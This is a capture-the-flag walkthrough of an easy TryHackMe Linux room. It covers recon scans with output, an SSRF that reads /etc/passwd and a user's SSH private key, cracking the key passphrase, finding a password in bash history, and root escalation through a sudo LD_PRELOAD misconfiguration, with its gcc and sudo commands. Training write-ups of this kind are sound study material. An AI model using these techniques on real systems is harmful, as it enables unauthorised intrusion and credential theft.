
---
# 1. Overview

```
- Platform - Tryhackme
- Difficulty - Easy
- Operating System - Linux
- Skills Learned - Privilege Escalation
```

---
# 2. Reconnaissance

```
- Started the recon with nmap - 
  
nmap -sC -sV -A -O -T4 10.48.162.222
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-10 15:28 IST
Nmap scan report for creative.thm (10.48.162.222)
Host is up (0.22s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 24:f9:0c:7f:e5:5e:2d:39:8f:f4:76:2a:2d:41:02:07 (RSA)
|   256 a6:3c:2c:1d:3b:4d:b8:96:59:4d:52:af:d0:1f:12:95 (ECDSA)
|_  256 d0:1d:25:ef:5a:cd:a7:b2:6d:24:73:79:9a:00:64:10 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Creative Studio | Free Bootstrap 4.3.x template
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|specialized|phone|storage-misc
Running (JUST GUESSING): Linux 4.X|5.X|3.X (91%), Crestron 2-Series (86%), Google Android 10.X|11.X|12.X (85%), HP embedded (85%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:crestron:2_series cpe:/o:linux:linux_kernel:3 cpe:/o:google:android:10 cpe:/o:google:android:11 cpe:/o:google:android:12 cpe:/h:hp:p2000_g3
Aggressive OS guesses: Linux 4.15 - 5.19 (91%), Linux 4.15 (90%), Linux 5.4 (90%), Crestron XPanel control system (86%), Linux 3.8 - 3.16 (86%), Android 10 - 12 (Linux 4.14 - 4.19) (85%), HP P2000 G3 NAS device (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 3 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   415.25 ms 192.168.128.1
2   ...
3   415.14 ms creative.thm (10.48.162.222)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 38.69 seconds
```

```
- Nmap helped us to find the open ports. So i visited site on port 80
- After doing some manual recon i didnt found anything special so i did some automated scan using gobuster and wfuzz.
```

## - WFUZZ

```
wfuzz -c -w /home/axchawkeye/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host: FUZZ.creative.thm" --hc 404,301,302 http://creative.thm/
 /usr/lib/python3/dist-packages/pyparsing/core.py:5637: SyntaxWarning:'return' in a 'finally' block
default
default
 /usr/lib/python3/dist-packages/wfuzz/plugin_api/base.py:60: SyntaxWarning:'return' in a 'finally' block
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://creative.thm/
Total requests: 110000

=====================================================================
ID           Response   Lines    Word       Chars       Payload        
=====================================================================

000000077:   200        19 L     66 W       591 Ch      "beta"         

Total time: 118.2539
Processed Requests: 4725
Filtered Requests: 4724
Requests/sec.: 39.95639
 /usr/lib/python3/dist-packages/wfuzz/wfuzz.py:78: UserWarning:Fatal exception: Pycurl error 28: Connection timed out after 90000 milliseconds

```

## - GoBuster

```
 gobuster dir -u "http://creative.thm/" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -x js,php,txt,html,git

===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://creative.thm/
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8
[+] Extensions:              js,php,txt,html,git
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index.html           (Status: 200) [Size: 37589]
/assets               (Status: 301) [Size: 178] [--> http://creative.thm/assets/]
/components.html      (Status: 200) [Size: 41148]

```

```
- Fuzzing helped me to find a hidden subdomain
```

![Pasted image 20261210161142](../../../../Images/Pasted%20image%2020261210161142.png)

```
- This seemed fishy i used burpsuite to intercept it and found url paramater so first i tried is do ssrf attack.
- This also means there is no filtering.
```

![Pasted image 20261210161428](../../../../Images/Pasted%20image%2020261210161428.png)

```
- After this i tried to find hidden servers on different ports thats why again i used "wfuzz".
```

---
# 3. Initial Access

```
- Once i got this initial access of ssrf vuln i started it exploiting by searching "127.0.0.1:1337/etc/passwd"
- The result confirmed there is saad user so i searched any other access such as ssh inside home directory.
```

![Pasted image 20261211125051](../../../../Images/Pasted%20image%2020261211125051.png)

```
- I searched for "127.0.0.1:1337/home/saad/.ssh/id_rsa" for key and i got it.
```

![Pasted image 20261211130939](../../../../Images/Pasted%20image%2020261211130939.png)

```
- After getting key i pasted it on my main machine and gave the permission for execution. 
```

![Pasted image 20261211131527](../../../../Images/Pasted%20image%2020261211131527.png) 
```
- Also the key was passphrase protected so i used john to crack the phrase and got the phrase.
  
- So i sshed to the server and got the initial access.
```

![Pasted image 20261211132043](../../../../Images/Pasted%20image%2020261211132043.png)

```
- Got the first flag.
```

![Pasted image 20261211132109](../../../../Images/Pasted%20image%2020261211132109.png)

---
# 4. Privilege Escalation

```
- Lets do privilege escalation to get access of root so first i thing is to try "sudo -l" it asked for password so i tried to look in "cat /home/saad/.bash_history"
  
- And boom we got the password.
```

![Pasted image 20261211134036](../../../../Images/Pasted%20image%2020261211134036.png)

![Pasted image 20261211134049](../../../../Images/Pasted%20image%2020261211134049.png)

```
- In order to do privilege escalation i took some help of chatgpt however i knew that we can get access of root using "LD_PRELOAD" but i wasnt sure about the steps.
```

![Pasted image 20261211141156](../../../../Images/Pasted%20image%2020261211141156.png)

![Pasted image 20261211141210](../../../../Images/Pasted%20image%2020261211141210.png)

![Pasted image 20261211141226](../../../../Images/Pasted%20image%2020261211141226.png)
# Privilege Escalation via LD_PRELOAD (Sudo Environment Variable Abuse)

### 1. What was the vulnerability?

We discovered that user `saad` could execute `/usr/bin/ping` as root using sudo.

When we ran:

```
sudo -l
```

We found:

```
env_keep+=LD_PRELOAD

(root) /usr/bin/ping
```

There were two important things here:

- **`env_keep+=LD_PRELOAD`**: Sudo was configured to preserve the `LD_PRELOAD` environment variable.
- **`(root) /usr/bin/ping`**: We were allowed to execute ping with root privileges.

### 2. What is LD_PRELOAD?

Think of a program as a machine that needs different components (libraries) to work.

Normally, Linux loads the required libraries when a program starts.

`LD_PRELOAD` allows us to tell Linux:

"Before loading the normal libraries, load this particular library first."

This means we can make a program load our own shared library.

### 3. What did we create?

We created a C program called:

```
exploit.c
```

Inside it, we wrote code that:

- `setuid(0)` — attempts to change the user ID to root.
- `setgid(0)` — attempts to change the group ID to root.
- `system()` — executes another command.
- Constructor function — automatically executes when the shared library loads.

In simple words, **we created a library that attempts to launch a root shell when loaded.**

### 4. Why did we compile it?

We compiled our C code into a shared library:

```
gcc -fPIC -shared -o exploit.so exploit.c
```

Why?

Because `LD_PRELOAD` loads shared libraries (`.so` files), not ordinary C source files.

So we converted:

```
exploit.c → exploit.so
```

### 5. How did we execute it?

We used:

```
sudo LD_PRELOAD=/home/saad/exploit.so /usr/bin/ping -c 1 127.0.0.1
```

What happened conceptually?

1. Sudo executed `ping` with root privileges.
2. The environment variable instructed the dynamic linker to load our shared library.
3. Our library's constructor attempted to execute automatically.
4. The code attempted to obtain root privileges and launch a shell.

### 6. How did we verify privilege escalation?

We checked:

```
whoami
id
```

If successful, we would see:

```
root
```

And:

```
uid=0(root)
```

---

## The entire attack in one sentence

**We exploited a sudo misconfiguration that preserved `LD_PRELOAD`, allowing us to attempt to load a custom shared library while executing an allowed program as root, potentially obtaining a root shell.**

## Remember these 5 concepts

|Concept|Simple meaning|
|---|---|
|Sudo|Execute commands with another user's privileges.|
|Environment variable|A variable that stores information used by programs.|
|LD_PRELOAD|Forces a custom shared library to load before normal libraries.|
|Shared library (.so)|A file containing reusable compiled code.|
|Constructor|A function that executes automatically when a library loads.|

---
